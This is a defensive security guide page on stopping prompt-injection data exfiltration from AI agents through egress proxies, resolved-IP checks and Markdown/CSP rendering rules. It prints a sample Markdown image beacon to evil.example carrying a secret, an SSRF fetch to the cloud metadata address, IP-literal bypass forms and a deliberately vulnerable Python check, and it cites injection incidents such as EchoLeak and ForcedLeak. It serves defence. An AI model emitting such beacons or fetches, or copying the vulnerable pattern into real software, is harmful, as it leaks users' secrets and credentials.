<!-- asp:meta id=K18 level=201 status=reviewed last_reviewed=2026-11 template=technique -->
# Egress allowlists, DNS filtering & URL rendering policies

> **ASP-K18** · 🟡 201 · Family: network · Maturity: ✅ production · Status: ✅ Reviewed · Last reviewed: 2026-11

## The intuition

**Indirect prompt injection wins only if stolen data has somewhere to go (`T04`, `A05`).** Because LLMs encode secrets neatly into query strings (`![x](https://evil.example/leak?d=SECRET)`), webhook JSON, or `fetch_url("http://169.254.169.254/...")` SSRF calls (`L03`, `L07`), **controlling outbound traffic at the network boundary (`egress proxy`) AND inside chat UI renderers (`CSP / Markdown policy`)** cuts off exfiltration even when the model is completely compromised (`B01`, `B11`).

## The picture

```mermaid
flowchart TB
    classDef untrusted fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef control fill:#fff8c5,stroke:#9a6700,color:#4d2d00
    classDef trusted fill:#dafbe1,stroke:#1a7f37,color:#116329

    Out["🟥 Outbound Request / Image URL<br/>from Agent or Markdown UI"]:::untrusted --> L1["🟨 Layer 1: UI Render Gate<br/>Strip/proxy external img & enforce CSP"]:::control
    L1 --> L2["🟨 Layer 2: Network Egress Proxy<br/>Resolve DNS · IP check · No redirects"]:::control
    L2 -->|"Approved global host"| OK["🟩 Allowed Vendor / Docs Host"]:::trusted
    L2 -->|"169.254.169.254 / evil.example"| Drop["🛑 Blocked Egress"]:::untrusted
    linkStyle 2 stroke:#1a7f37,stroke-width:2px
    linkStyle 3 stroke:#cf222e,stroke-width:2px
```

Notice why **UI rendering (`K21`) and network egress proxies (`L07`) must work together**: `EchoLeak` (`B01`) and `ForcedLeak` (`B11`) leaked secrets **via the user's browser**, bypassing server firewalls completely when expired CSP hosts or proxy image URLs stayed allowlisted.

## How it works

1. **Enforce outbound filtering at Layer 3 / network namespace ([K17 · Sandboxing agents](K17-sandboxing.md)):**
   - Never rely solely on environment variables like `HTTP_PROXY` / `HTTPS_PROXY` (tools and compiled binaries ignore env vars trivially).
   - Strip direct internet and raw UDP/DNS (`port 53`) inside agent namespaces so traffic flows strictly through an explicit HTTP/CONNECT proxy (`S01`, `S03`).
   - Do **not** equate Kubernetes `NetworkPolicy` or DNS-snooping `Cilium toFQDNs` with an L7 CONNECT proxy: `toFQDNs` misses hardcoded IP bypasses, DNS-over-HTTPS (`DoH`), and **shared CDN IP co-tenancy** behind Cloudflare/Fastly edges.

2. **Enforce scheme, host allowlist, resolved-IP checks, and socket-level IP pinning (`Lab L07`, `F14`, `K15`):**
   - Default strictly to **`https` only** (`allow plain http exclusively for explicitly configured local broker sidecars`, `K19`); block `file://`, `gopher://`, `user@host` authority confusion, and **raw / non-canonical IP literals (`127.1`, `0177.0.0.1`, `2130706433`, IPv6 zone IDs `%eth0`)** while stripping trailing dots (`rstrip(".")`, `B09`) against `ALLOWED_HOSTS`.
   - Resolve DNS once immediately before connect, recursively unwrap `ip.ipv4_mapped`, and pair `!ip.is_global` with explicit CIDR denials for **`0.0.0.0/8`**, **CGNAT `100.64.0.0/10`** (`CVE-2024-4032`), **multicast (`224.0.0.0/4`)**, **NAT64 (`64:ff9b::/96`, `64:ff9b:1::/48`)**, and **IPv6 transition ranges (`::/96`, `2002::/16`, `2001::/32`)**.
   - **Connect directly to the pinned validated IP while preserving the original `Host` header and TLS `server_hostname` (`SNI`)** so full TLS certificate/SAN verification stays enabled (`never verify=False`, `X09`), **disable HTTP `3xx` redirects**, and enforce cloud IMDSv2 (`hop limit 1`) / GCP `Metadata-Flavor: Google` / Azure `Metadata: true`.

   > [!WARNING]
   > **Python `ip.is_global` NAT64 & multicast trap:** Even in Python `3.12.7`, `ipaddress.ip_address("224.0.0.1").is_global` and `ipaddress.ip_address("64:ff9b::169.254.169.254").is_global` both return `True`! Always pair `is_global` with explicit non-public CIDR checks and socket IP pinning (`X09`).

   ```python
   # ❌ VULNERABLE: bare is_global passes NAT64/multicast + requests re-resolves DNS (TOCTOU) + follows 302s
   ip = ipaddress.ip_address(socket.gethostbyname(urlparse(url).hostname))
   if ip.is_global:
       requests.get(url, timeout=5)  # 2nd DNS lookup may rebind to 169.254.169.254

   # ✅ HARDENED: explicit CIDR blocks + single DNS pin preserving TLS SNI & no redirects (details in X09)
   ips = resolve_and_assert_public(host)        # denies CGNAT/0.0.0.0/8/multicast/NAT64/ipv4_mapped
   pinned_https_get(url, pinned_ip=ips[0], allow_redirects=False)  # binds IP + passes server_hostname=host
   ```

3. **Lock down CSP & Markdown rendering (`B01`, `B11`, `Lab L03`):**
   - Disable remote image auto-loading, link unfurling, and dynamic external URLs from LLM outputs (`K21`).
   - Audit CSP and trusted proxy hostnames continuously so `$5` expired domains cannot revive exfiltration channels (`ForcedLeak`, `B11`).

## What it stops — and what it doesn't

| Stops | Does not stop |
|---|---|
| Arbitrary webhook/HTTP exfiltration (`A05`), Markdown image beacons (`L03`), cloud IMDS & internal SSRF (`L07`), and browser DNS-tunnel leaks | Exfiltration abusing an **intentionally allowlisted external SaaS** already permitted for work (`e.g. posting secrets inside a public GitHub PR comment on github.com`, `B02`) |
| Expired-domain CSP bypasses (`ForcedLeak`) once stale domains are scrubbed | Exfiltration through **local authorized output channels** unless paired with Rule-of-Two taint locks (`D04`, `K13`) |

## Costs & trade-offs

- **Allowlist maintenance:** Legitimate web-browsing or SaaS integrations must register explicit approved domains; broad `*` wildcard allowlists (`"allow *.amazonaws.com"`) collapse protection because attackers also host buckets/proxies on major clouds (`B11`, `Azure Blob` bypasses).
- **Redirect & proxy latency:** Disabling HTTP redirects and resolving pinned IPs through a central proxy adds mild routing plumbing handled once in shared client libraries.

## Where it comes from

- **Classic origin:** Egress filtering (`FW` allowlists), SSRF defense (`F14`), Content Security Policy (`F15`).
- **Agentic incidents:** ChatGPT plugins / Bard / Slack AI (`A05`), `EchoLeak` (`B01`, `CVE-2025-32711`), `ForcedLeak` (`B11`), `AgentFlayer`, `Perplexity Comet` (`B09`), and `mcp-atlassian` unauth SSRF (`CVE-2026-27826`).

## Related techniques

- [A05 · Data exfiltration channels](../../04-attack-classes/A05-exfiltration-channels/README.md) · [K21 · Safe rendering](K21-safe-rendering.md) · [K15 · Argument guards](K15-argument-guards.md)
- **Break-and-Fix labs:** [L03 · Markdown image exfil](../../labs/L03-markdown-image-exfil/README.md) · [L07 · SSRF in a fetch tool](../../labs/L07-ssrf/README.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: K17 · Sandboxing agents](K17-sandboxing.md) · [📚 Part 7B](README.md) · [Next: K19 · Secret brokering & redaction ➡](K19-secret-brokering.md) · [🏠 Home](../../README.md)
<!-- END:NAV -->
